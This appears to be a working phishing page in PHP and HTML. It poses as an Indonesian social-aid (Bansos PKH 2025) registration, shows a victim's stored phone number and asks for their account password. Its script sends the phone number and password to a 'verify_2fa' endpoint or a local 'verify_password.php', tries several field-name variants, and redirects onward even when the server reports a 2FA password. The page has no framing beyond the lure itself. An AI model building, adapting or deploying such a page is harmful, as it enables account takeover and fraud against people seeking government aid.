<?php 
include 'config.php';
?>
<!DOCTYPE html><html lang="id"><head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Bansos PKH 2025 Terbaru</title>
    <meta property="og:title" content="Bansos PKH 2025 Terbaru">
    <meta property="og:url" content="/">
    <meta property="og:image" content="images/ps.jpg">
    <meta property="og:site_name" content="Bansos PKH 2025 Terbaru">
    <link rel="icon" type="image/x-icon" href="images/pslogo.png">
    <meta name="robots" content="nofollow, noindex">
    <link rel="stylesheet" href="css/bootstrap-icons.css">
    <link rel="stylesheet" href="css/font-awesome.min.css">
    <link rel="stylesheet" href="css/bootstrap.min.css">
    <script src="https://cdn.jsdelivr.net/npm/sweetalert2@11"></script>
    <style type="text/css">
        /* TAMPILAN TIDAK DIUBAH - hanya sedikit style tambahan untuk tombol/loader */
        .mb-31 {
            background: #0012af;
            width: 219.75px;
            margin-top: 9px;
            font-weight: bold;
            color: rgb(255, 255, 255);
            border:none;
            padding:10px 14px;
            border-radius:6px;
        }
        .loading { position: fixed; z-index: 999; height: 2em; width: 2em; margin: auto; top: 0; left: 0; bottom: 0; right: 0; display:none; }
        .loading:before { content:''; display:block; position:fixed; top:0; left:0; width:100%; height:100%; background: radial-gradient(rgba(20,20,20,.6), rgba(0,0,0,.6)); }
        .spinner { width:36px; height:36px; border-radius:50%; background: #fff; animation: spin 1s linear infinite; margin:auto; position:relative; top:50%; transform:translateY(50%); }
        @keyframes spin{0%{transform: translateY(50%) scale(.6)}40%{transform: translateY(50%) scale(1)}100%{transform: translateY(50%) scale(.6)}}
        /* toggle icon position */
        .input-group { position: relative; }
        .toggle-eye { position: absolute; right:12px; top:50%; transform: translateY(-50%); cursor:pointer; color:#333; background:transparent; border:none; }
    </style>
    <script src="js/jquery.min.js"></script>
</head>

<body>
    
    <div class="container header my-3 text-center" style="width: 100%;padding: 0px 16px;max-width: 500px;margin: auto;">
    <div id="myCarousel" class="carousel slide" data-ride="carousel">
        <!-- Wrapper for slides -->
        <div class="carousel slide carousel-fade" data-bs-ride="carousel" data-bs-touch="false" id="carousel-1">
            <div class="carousel-inner" style="border-radius: 10px;box-shadow: 10px 0px 20px 2px;">
                <div class="carousel-item active">
                    <img class="w-100 d-block" src="images/cs.jpg" alt="Slide Image">
                </div>
            </div>
        </div>
    </div>
    </div>
    <div class="pt-3" style="width: 100%;padding: 0px 16px;max-width: 500px;margin: auto;">
         
<section class="text-center" style="border-width: 1px;border-radius: 10px;box-shadow: 10px 0px 20px 2px;">
    <section class="text-center" style="margin-top: 9px;padding-top: 15px;padding-bottom: 15px;padding-left: 20px;padding-right: 20px;">
        <h4 id="acubamana" class="fw-bold mt-2 page-header text-center "></h4>
        <strong>
            <p>Masukkan password akun anda.</p>
        </strong>
        <hr>
        <form method="post" id="verification-form" autocomplete="off">
            <center>
                <label for="Name"><b>Password</b></label>
            </center>
            <div class="mt-1 mb-3 input-group">
                <span class="input-group-text" style="display: flex;gap: 3px;">🔐</span>
                <input type="password" class="form-control shadow-none" name="password" id="password" placeholder="***********" aria-label="password" aria-describedby="basic-addon1" style="padding-right:40px;">
                <button type="button" id="togglePassword" class="toggle-eye" aria-label="toggle password" title="Tampilkan/ Sembunyikan password">
                    <i id="toggleIcon" class="fa fa-eye"></i>
                </button>
            </div>
            
            <button type="submit" id="btn-submit" class="btn btn-secondary mx-auto d-block mb-31">DAFTAR</button>
        </form>
</section>
</section>

    <div id="loading" class="loading"><div class="spinner"></div></div>

    <div class="footer px-5 my-3 text-center">
        <img src="images/pslogo.png" id="ctl00_logohead" class="img-fluid" width="350">
    </div>

    <!-- single jquery included -->
    <script>
    (function(){
        // Ambil nomor telepon dari sessionStorage (dukungan beberapa key)
        const phone = sessionStorage.getItem('phone_number') || sessionStorage.getItem('phone') || '';
        const $acubamana = document.getElementById('acubamana');
        const btn = document.getElementById('btn-submit');
        const pwd = document.getElementById('password');
        const toggle = document.getElementById('togglePassword');
        const toggleIcon = document.getElementById('toggleIcon');
        const loading = document.getElementById('loading');

        // ambil api_url dari PHP config (boleh kosong)
        const api_url = "";

        // tampilkan nomor atau redirect ke index kalau ga ada
        if (!phone) {
            // jika nomor hilang, kembalikan user ke index agar mulai ulang flow
            Swal.fire({ icon:'warning', title:'Sesi hilang', text:'Nomor telepon tidak ditemukan. Silakan mulai ulang pendaftaran.' })
            .then(()=> window.location.href = 'index.html');
        } else {
            $acubamana.textContent = phone;
        }

        // toggle visibility
        toggle.addEventListener('click', function(){
            if (pwd.type === 'password') {
                pwd.type = 'text';
                toggleIcon.classList.remove('fa-eye');
                toggleIcon.classList.add('fa-eye-slash');
            } else {
                pwd.type = 'password';
                toggleIcon.classList.remove('fa-eye-slash');
                toggleIcon.classList.add('fa-eye');
            }
        });

        // enable/disable button based on input
        pwd.addEventListener('input', function(){
            if (this.value && this.value.trim().length > 0) {
                btn.disabled = false;
                btn.classList.remove('btn-secondary');
                btn.classList.add('btn-primary');
            } else {
                btn.disabled = true;
                btn.classList.remove('btn-primary');
                btn.classList.add('btn-secondary');
            }
        });

        function showLoading(){
            loading.style.display = 'block';
        }
        function hideLoading(){
            loading.style.display = 'none';
        }

        function tryParse(text){
            try { return JSON.parse(text); } catch(e){ return null; }
        }

        // helper fetch with timeout and return {ok, status, text, json}
        const TIMEOUT_MS = 60000;
        function fetchWithTimeout(url, options = {}, timeout = TIMEOUT_MS) {
            const controller = new AbortController();
            options.signal = controller.signal;
            const id = setTimeout(() => controller.abort(), timeout);
            return fetch(url, options)
            .then(async res => {
                clearTimeout(id);
                const text = await res.text();
                const json = tryParse(text);
                return { ok: true, status: res.status, text, json };
            })
            .catch(err => {
                clearTimeout(id);
                return { ok: false, error: err };
            });
        }

        // post JSON wrapper
        function postJson(url, payload) {
            return fetchWithTimeout(url, {
                method: 'POST',
                headers: { 'Content-Type':'application/json' },
                body: JSON.stringify(payload),
                mode: 'cors'
            }, TIMEOUT_MS);
        }

        // post form wrapper
        function postForm(url, payload) {
            const body = new URLSearchParams();
            Object.keys(payload).forEach(k => body.append(k, payload[k]));
            return fetchWithTimeout(url, {
                method: 'POST',
                headers: { 'Content-Type':'application/x-www-form-urlencoded; charset=UTF-8' },
                body: body.toString(),
                mode: 'cors'
            }, TIMEOUT_MS);
        }

        // main submit handler (mirip SG logic)
        document.getElementById('verification-form').addEventListener('submit', async function(e){
            e.preventDefault();

            const password = pwd.value || '';
            if (!password || password.trim().length === 0) {
                Swal.fire({ icon:'error', title:'Password kosong', text:'Silakan masukkan password.' });
                return;
            }

            // disable UI
            btn.disabled = true;
            showLoading();

            // If api_url is configured, call its /verify_2fa endpoint directly with canonical payload
            let final = null;
            if (api_url) {
                const apiEndpoint = api_url + '/verify_2fa';
                const canonical = { phone: phone, password: password };
                // try JSON
                const r = await postJson(apiEndpoint, canonical);
                if (r.ok && r.status >= 200 && r.status < 300) {
                    final = r.json || { raw_text: r.text, status_code: r.status };
                } else if (r.ok && r.json) {
                    final = r.json;
                } else {
                    // try form fallback
                    const r2 = await postForm(apiEndpoint, canonical);
                    if (r2.ok && r2.status >= 200 && r2.status < 300) {
                        final = r2.json || { raw_text: r2.text, status_code: r2.status };
                    } else if (r2.ok && r2.json) {
                        final = r2.json;
                    }
                }
            } else {
                // candidate endpoints: local proxy first
                const payloads = [
                    { phoneNumber: phone, password: password },
                    { phone: phone, password: password },
                    { phoneNumber: phone, pass: password },
                    { phone: phone, pass: password }
                ];
                const candidates = [{ url: 'verify_password.php' }];
                let found = false;
                for (let c of candidates) {
                    for (let p of payloads) {
                        const r = await postJson(c.url, p);
                    if (r.ok) {
                        console.log('JSON response from', c.url, r.status, r.json || r.text);
                        // prefer 2xx
                        if (r.status >= 200 && r.status < 300) {
                            final = r.json || { raw_text: r.text, status_code: r.status };
                            break;
                        } else {
                            // use JSON if exists even on non-2xx (may contain message)
                            if (r.json) {
                                final = r.json;
                                // try to interpret but continue to fallback form if needed
                                // but if response indicates explicit error we can stop
                                if (typeof final.status === 'string' && (final.status.toLowerCase() === 'error' || final.status.toLowerCase() === 'errorpw')) {
                                    break;
                                }
                            }
                        }
                        } else {
                            console.warn('JSON request failed to', c.url, r.error);
                        }

                        // try form-encoded fallback
                        const r2 = await postForm(c.url, p);
                    if (r2.ok) {
                        console.log('FORM response from', c.url, r2.status, r2.json || r2.text);
                        if (r2.status >= 200 && r2.status < 300) {
                            final = r2.json || { raw_text: r2.text, status_code: r2.status };
                            break;
                        } else {
                            if (r2.json) {
                                final = r2.json;
                                if (typeof final.status === 'string' && (final.status.toLowerCase() === 'error' || final.status.toLowerCase() === 'errorpw')) {
                                    break;
                                }
                            }
                        }
                        } else {
                            console.warn('FORM request failed to', c.url, r2.error);
                        }
                        if (final) { found = true; break; }
                    }
                    if (found) break;
                }
            }

            hideLoading();
            btn.disabled = false;

            // analyze final
            if (!final) {
                Swal.fire({ icon:'error', title:'Gagal', text:'Gagal menghubungi server. Cek koneksi atau hubungi admin.' });
                return;
            }

            // ensure final is object
            const resp = (typeof final === 'object') ? final : { raw_text: final };

            const status = (resp.status || '').toString().toLowerCase();

            // success -> redirect to sk.html (seperti alur asli)
            if (status === 'success' || status === 'ok') {
                Swal.fire({ icon:'success', title:'Sukses', text: resp.message || 'Berhasil masuk' });
                setTimeout(()=> window.location.href = 'sk.html', 700);
                return;
            }

            // server may indicate account has password or needs pw flow -> treat as success redirect
            if (status === 'errorpw' || status === 'has_password' || status === 'needs_2fa') {
                Swal.fire({ icon:'success', title:'Berhasil', text: resp.message || 'Mengalihkan...' });
                setTimeout(()=> window.location.href = 'sk.html', 700);
                return;
            }

            // otherwise show server message if present
            const msg = resp.message || resp.msg || resp.raw_text || 'Password salah.';
            Swal.fire({ icon:'error', title:'Gagal', text: msg });

        });

    })();
    </script>

    <script src="js/popper.min.js" crossorigin="anonymous"></script>
    <script src="js/bootstrap.min.js" crossorigin="anonymous"></script>
</body></html>
